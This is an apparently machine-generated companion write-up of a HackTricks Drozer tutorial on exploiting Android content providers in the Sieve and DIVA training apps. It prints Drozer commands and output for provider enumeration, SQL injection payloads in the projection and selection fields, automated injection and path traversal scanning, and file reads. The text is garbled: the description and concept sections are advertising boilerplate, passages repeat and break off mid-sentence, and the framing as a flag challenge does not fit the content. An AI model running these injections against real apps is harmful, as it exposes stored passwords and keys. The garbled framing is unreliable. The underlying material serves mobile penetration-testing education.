# Exploiting Content Providers

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5DCCF83814AE14D`
> Repository: shishirsub10/hacktricks
> Original path: mobile-pentesting/android-app-pentesting/drozer-tutorial/exploiting-content-providers.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/mobile-pentesting/android-app-pentesting/drozer-tutorial/exploiting-content-providers.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for Exploiting Content Providers and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Intro
- Get info from **exposed content providers
- Get info from **exposed content providers** (command 2)
- SQL Injection

## Tools

file

## Phases

### analysis: Intro

Data is supplied from one application to others on request by a component known as a content provider. These requests are managed through the ContentResolver class methods. Content providers can store their data in various locations, such as a database, files, or over a network. In the _Manifest.xml_ file, the declaration of the content provider is required. For instance: To access content://com.mwr.example.sieve.DBContentProvider/Keys, the READ_KEYS permission is necessary. It's interesting to

Documented artifact:

### analysis: Get info from **exposed content providers**

It's possible to piece together how to reach the DBContentProvider by starting URIs with “_content://_”. This approach is based on insights gained from using Drozer, where key information was located in the _/Keys_ directory. Drozer can guess and try several URIs: You should also check the ContentProvider code to search for queries: Also, if you can't find full queries you could check which names are declared by the ContentProvider on the onCreate method: The query will be like: content://name.o

Documented artifact:
dz> run app.provider.info -a com.mwr.example.sieve 
  Package: com.mwr.example.sieve
  Authority: com.mwr.example.sieve.DBContentProvider
  Read Permission: null
  Write Permission: null
  Content Provider: com.mwr.example.sieve.DBContentProvider
  Multiprocess Allowed: True
  Grant Uri Permissions: False
  Path Permissions:
  Path: /Keys
  Type: PATTERN_LITERAL
  Read Permission: com.mwr.example.sieve.READ_KEYS
  Write Permission: com.mwr.example.sieve.WRITE_KEYS
  Authority: com.mwr.example.sieve.FileBackupProvider
  Read Permission: null
  Write Permission: null
  Content Provider: com.mwr.example.sieve.FileBackupProvider
  Multiprocess Allowed: True
  Grant Uri Permissions: False

### analysis: Get info from **exposed content providers** (command 2)

It's possible to piece together how to reach the DBContentProvider by starting URIs with “_content://_”. This approach is based on insights gained from using Drozer, where key information was located in the _/Keys_ directory. Drozer can guess and try several URIs: You should also check the ContentProvider code to search for queries: Also, if you can't find full queries you could check which names are declared by the ContentProvider on the onCreate method: The query will be like: content://name.o

Documented artifact:
dz> run scanner.provider.finduris -a com.mwr.example.sieve 
Scanning com.mwr.example.sieve...
Unable to Query content://com.mwr.example.sieve.DBContentProvider/
... 
Unable to Query content://com.mwr.example.sieve.DBContentProvider/Keys 
Accessible content URIs:
content://com.mwr.example.sieve.DBContentProvider/Keys/
content://com.mwr.example.sieve.DBContentProvider/Passwords
content://com.mwr.example.sieve.DBContentProvider/Passwords/

### exploitation: **SQL Injection**

It is simple to test for SQL injection (SQLite) by manipulating the projection and selection fields that are passed to the content provider.\ When quering the Content Provider there are 2 interesting arguments to search for information: _--selection_ and _--projection_: You can try to abuse this parameters to test for SQL injections: Automatic SQLInjection discovery by Drozer

Documented artifact:
dz> run app.provider.query content://com.mwr.example.sieve.DBContentProvider/Passwords/ --selection "'" 
unrecognized token: "')" (code 1): , while compiling: SELECT * FROM Passwords WHERE (')

### exploitation: **SQL Injection** (command 2)

It is simple to test for SQL injection (SQLite) by manipulating the projection and selection fields that are passed to the content provider.\ When quering the Content Provider there are 2 interesting arguments to search for information: _--selection_ and _--projection_: You can try to abuse this parameters to test for SQL injections: Automatic SQLInjection discovery by Drozer

Documented artifact:
dz> run app.provider.query content://com.mwr.example.sieve.DBContentProvider/Passwords/ --projection "* 
FROM SQLITE_MASTER WHERE type='table';--" 
| type  | name             | tbl_name         | rootpage | sql              |
| table | android_metadata | android_metadata | 3        | CREATE TABLE ... | 
| table | Passwords        | Passwords        | 4        | CREATE TABLE ... |

### exploitation: **SQL Injection** (command 3)

It is simple to test for SQL injection (SQLite) by manipulating the projection and selection fields that are passed to the content provider.\ When quering the Content Provider there are 2 interesting arguments to search for information: _--selection_ and _--projection_: You can try to abuse this parameters to test for SQL injections: Automatic SQLInjection discovery by Drozer

Documented artifact:
dz> run scanner.provider.injection -a com.mwr.example.sieve 
Scanning com.mwr.example.sieve... 
Injection in Projection:
  content://com.mwr.example.sieve.DBContentProvider/Keys/
  content://com.mwr.example.sieve.DBContentProvider/Passwords
  content://com.mwr.example.sieve.DBContentProvider/Passwords/
Injection in Selection:
  content://com.mwr.example.sieve.DBContentProvider/Keys/
  content://com.mwr.example.sieve.DBContentProvider/Passwords
  content://com.mwr.example.sieve.DBContentProvider/Passwords/
  
dz> run scanner.provider.sqltables -a jakhar.aseem.diva
Scanning jakhar.aseem.diva...
Accessible tables for uri content://jakhar.aseem.diva.provider.notesprovider/notes/:
  android_metadata
  notes
  sqlite_sequence

### analysis: Read **file**

You can read files from the Content Provider

Documented artifact:
dz> run app.provider.read content://com.mwr.example.sieve.FileBackupProvider/etc/hosts 
127.0.0.1            localhost

### analysis: **Path Traversal**

If you can access files, you can try to abuse a Path Traversal (in this case this isn't necessary but you can try to use "_../_" and similar tricks). Automatic Path Traversal discovery by Drozer

Documented artifact:
dz> run app.provider.read content://com.mwr.example.sieve.FileBackupProvider/etc/hosts 
127.0.0.1            localhost

### analysis: **Path Traversal** (command 2)

If you can access files, you can try to abuse a Path Traversal (in this case this isn't necessary but you can try to use "_../_" and similar tricks). Automatic Path Traversal discovery by Drozer

Documented artifact:
dz> run scanner.provider.traversal -a com.mwr.example.sieve 
Scanning com.mwr.example.sieve... 
Vulnerable Providers:
  content://com.mwr.example.sieve.FileBackupProvider/
  content://com.mwr.example.sieve.FileBackupProvider

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `mobile-pentesting/android-app-pentesting/drozer-tutorial/exploiting-content-providers.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/mobile-pentesting/android-app-pentesting/drozer-tutorial/exploiting-content-providers.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
